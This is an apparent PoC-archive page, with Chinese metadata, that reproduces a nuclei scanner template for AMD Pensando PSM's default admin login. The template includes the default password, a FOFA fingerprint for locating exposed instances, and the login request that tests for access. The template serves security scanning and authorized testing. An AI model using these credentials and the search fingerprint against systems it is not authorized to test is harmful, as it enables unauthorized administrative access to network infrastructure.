---
title: 'pensando-default-login: AMD Pensando PSM - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: AMD Pensando PSM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/pensando/pensando-default-login.yaml
biupoc_url: https://poc.biu.life/ti/vx-scGKlMFYtoMHkx0Il0RZK_pEseMQlPN0IgtBsQFLwI0fhxdVo9_ctWpAQ02shB5SeE-EUURPNlJpPESPx7UGWGz4P
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/pensando/pensando-default-login.yaml
- https://s4e.io/tools/amd-pensando-psm-default-login-scanner
- https://arubanetworking.hpe.com/techdocs/Pensando/AMD_Pensando_PSM_for_DSS_Guide-1.72.1-T.pdf
- https://arubanetworking.hpe.com/techdocs/Pensando/AMD_Pensando_PSM_for_DSS_Guide-1.62.2.pdf
- https://hub.docker.com/r/maxpower86/psm-buddy
- https://developer.arubanetworks.com/afc/reference/addpsmconfig-1
- https://arubanetworking.hpe.com/techdocs/Pensando/AMD_Pensando_PSM_for_DSS_Guide-1.119.1-T.pdf
- https://www.amd.com/content/dam/amd/en/documents/pensando-technical-docs/data-sheets/aruba-cx-10000-series-datasheet.pdf
- https://www.coursehero.com/file/220605853/AMD-Pensando-PSM-for-DSS-Guidepdf/
---

# pensando-default-login: AMD Pensando PSM - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vx-scGKlMFYtoMHkx0Il0RZK_pEseMQlPN0IgtBsQFLwI0fhxdVo9_ctWpAQ02shB5SeE-EUURPNlJpPESPx7UGWGz4P) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：AMD Pensando PSM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The AMD Pensando Policy and Services Manager used a default password for the admin account.This allowed instances to be accessed using the default credentials.

## PoC

```yaml
id: pensando-default-login

info:
  name: AMD Pensando PSM - Default Login
  author: tpierru
  severity: high
  description: |
    The AMD Pensando Policy and Services Manager used a default password for the admin account.This allowed instances to be accessed using the default credentials.
  reference:
    - https://www.amd.com/en/solutions/data-center/networking.html
    - https://arubanetworking.hpe.com/techdocs/Pensando/AMD_Pensando_PSM_for_DSS_Guide-1.72.1-T.pdf
  metadata:
    verified: true
    fofa-query: icon_hash="1907840597"
  tags: pensando,default-login,vuln

variables:
  username: 'admin'
  password: 'Pensando0$'

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: dsl
        internal: true
        dsl:
          - 'contains(body,"<title>AMD Pensando PSM</title>")'
          - 'status_code == 200'
        condition: and

  - raw:
      - |
        POST /v1/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"username":"{{username}}","password":"{{password}}","tenant":"default"}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "\"name\":\"admin\"")'
          - 'contains(content_type, "application/json")'
        condition: and
# digest: 4a0a00473045022059b9ba10a33f6c65e16c81346753c7d4959007018e010bb1c51e13fec1d51341022100e3dbe6209b2004d04ea7e700f2b3bf4ab27c804107ec9c5c4447d80e6dc624a0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pensando-default-login-amd-pensando-psm-default-login.yaml`](../../pocs/2025/2025_pensando-default-login-amd-pensando-psm-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/pensando/pensando-default-login.yaml
- https://s4e.io/tools/amd-pensando-psm-default-login-scanner
- https://arubanetworking.hpe.com/techdocs/Pensando/AMD_Pensando_PSM_for_DSS_Guide-1.72.1-T.pdf
- https://arubanetworking.hpe.com/techdocs/Pensando/AMD_Pensando_PSM_for_DSS_Guide-1.62.2.pdf
- https://hub.docker.com/r/maxpower86/psm-buddy
- https://developer.arubanetworks.com/afc/reference/addpsmconfig-1
- https://arubanetworking.hpe.com/techdocs/Pensando/AMD_Pensando_PSM_for_DSS_Guide-1.119.1-T.pdf
- https://www.amd.com/content/dam/amd/en/documents/pensando-technical-docs/data-sheets/aruba-cx-10000-series-datasheet.pdf
- https://www.coursehero.com/file/220605853/AMD-Pensando-PSM-for-DSS-Guidepdf/
